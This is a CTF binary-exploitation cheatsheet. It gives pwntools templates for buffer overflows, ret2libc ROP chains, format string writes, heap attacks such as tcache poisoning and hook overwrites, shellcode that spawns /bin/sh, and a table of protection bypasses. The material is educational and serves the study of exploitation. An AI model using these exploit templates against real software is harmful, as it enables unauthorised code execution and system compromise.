# Binary Exploitation (PWN) Cheatsheet
> Key patterns from CTF writeups and community resources

---

## First Steps

```bash
# Check binary protections
checksec --file=./binary

# Understand the binary
file ./binary
strings ./binary | grep -i flag
ltrace ./binary
strace ./binary
```

**Protection meanings:**
- **NX (No Execute):** Can't execute shellcode on stack → use ROP
- **ASLR:** Addresses randomized → need leak
- **PIE:** Binary base randomized → need PIE leak
- **Canary:** Stack cookie → need canary leak or bypass
- **RELRO (Full):** GOT is read-only → can't overwrite GOT

---

## Buffer Overflow

```python
from pwn import *

# Find offset
# 1. Generate pattern
cyclic(200)
# 2. Find offset from crash address
cyclic_find(0x61616168)  # or cyclic_find(b'haaa')

# Basic exploit template
elf = ELF('./binary')
p = process('./binary')  # or remote('host', port)

offset = 72  # found from cyclic
payload = b'A' * offset
payload += p64(elf.symbols['win_function'])  # overwrite RIP

p.sendline(payload)
p.interactive()
```

---

## Return Oriented Programming (ROP)

```python
from pwn import *

elf = ELF('./binary')
rop = ROP(elf)

# Find gadgets
# ROPgadget --binary ./binary | grep "pop rdi"
pop_rdi = rop.find_gadget(['pop rdi', 'ret'])[0]
ret = rop.find_gadget(['ret'])[0]  # stack alignment

# ret2libc (call system("/bin/sh"))
# 1. Leak libc address via GOT
payload = flat(
    b'A' * offset,
    pop_rdi,
    elf.got['puts'],
    elf.plt['puts'],
    elf.symbols['main']  # return to main for second stage
)

# 2. Calculate libc base from leak
leaked = u64(p.recvline().strip().ljust(8, b'\x00'))
libc.address = leaked - libc.symbols['puts']

# 3. Call system("/bin/sh")
payload2 = flat(
    b'A' * offset,
    ret,              # stack alignment (Ubuntu)
    pop_rdi,
    next(libc.search(b'/bin/sh\x00')),
    libc.symbols['system']
)
```

---

## Format String

```python
# Leak stack values
%p %p %p %p %p %p     # leak pointers
%6$p                   # leak 6th argument directly
%s                     # read string from pointer on stack

# Write with %n
# %n writes number of chars printed so far
# Use pwntools fmtstr_payload:
from pwn import *
payload = fmtstr_payload(offset, {target_addr: value})

# GOT overwrite via format string
# Overwrite GOT entry of exit() with win() address
```

---

## Heap Exploitation

```
Key concepts:
- Use-After-Free (UAF): Free chunk, allocate same size, control freed data
- Double Free: Free same chunk twice → arbitrary write
- Heap Overflow: Overflow into next chunk's metadata
- Tcache poisoning (glibc 2.26+): Overwrite tcache fd pointer

Common approach:
1. Leak heap/libc address
2. Achieve arbitrary write primitive
3. Overwrite __free_hook or __malloc_hook with system/one_gadget
```

---

## Shellcode (NX Disabled)

```python
from pwn import *
context.arch = 'amd64'

# Generate shellcode
shellcode = asm(shellcraft.sh())

# mmap/mprotect shellcode (when partial NX)
shellcode = asm(shellcraft.linux.mprotect(addr, size, 7))  # RWX
shellcode += asm(shellcraft.sh())
```

---

## Pwntools Template

```python
#!/usr/bin/env python3
from pwn import *

# Configuration
binary = './challenge'
elf = ELF(binary)
context.binary = elf
# libc = ELF('./libc.so.6')

# Connection
def conn():
    if args.REMOTE:
        return remote('host', port)
    return process(binary)

p = conn()

# --- Exploit here ---

p.interactive()
```

---

## Quick Reference

| Protection | Bypass |
|-----------|--------|
| NX | ROP chain, ret2libc |
| ASLR | Leak libc/stack address |
| PIE | Leak binary base, partial overwrite |
| Canary | Leak via format string, brute force (fork) |
| Full RELRO | Can't GOT overwrite → target hooks/stack |
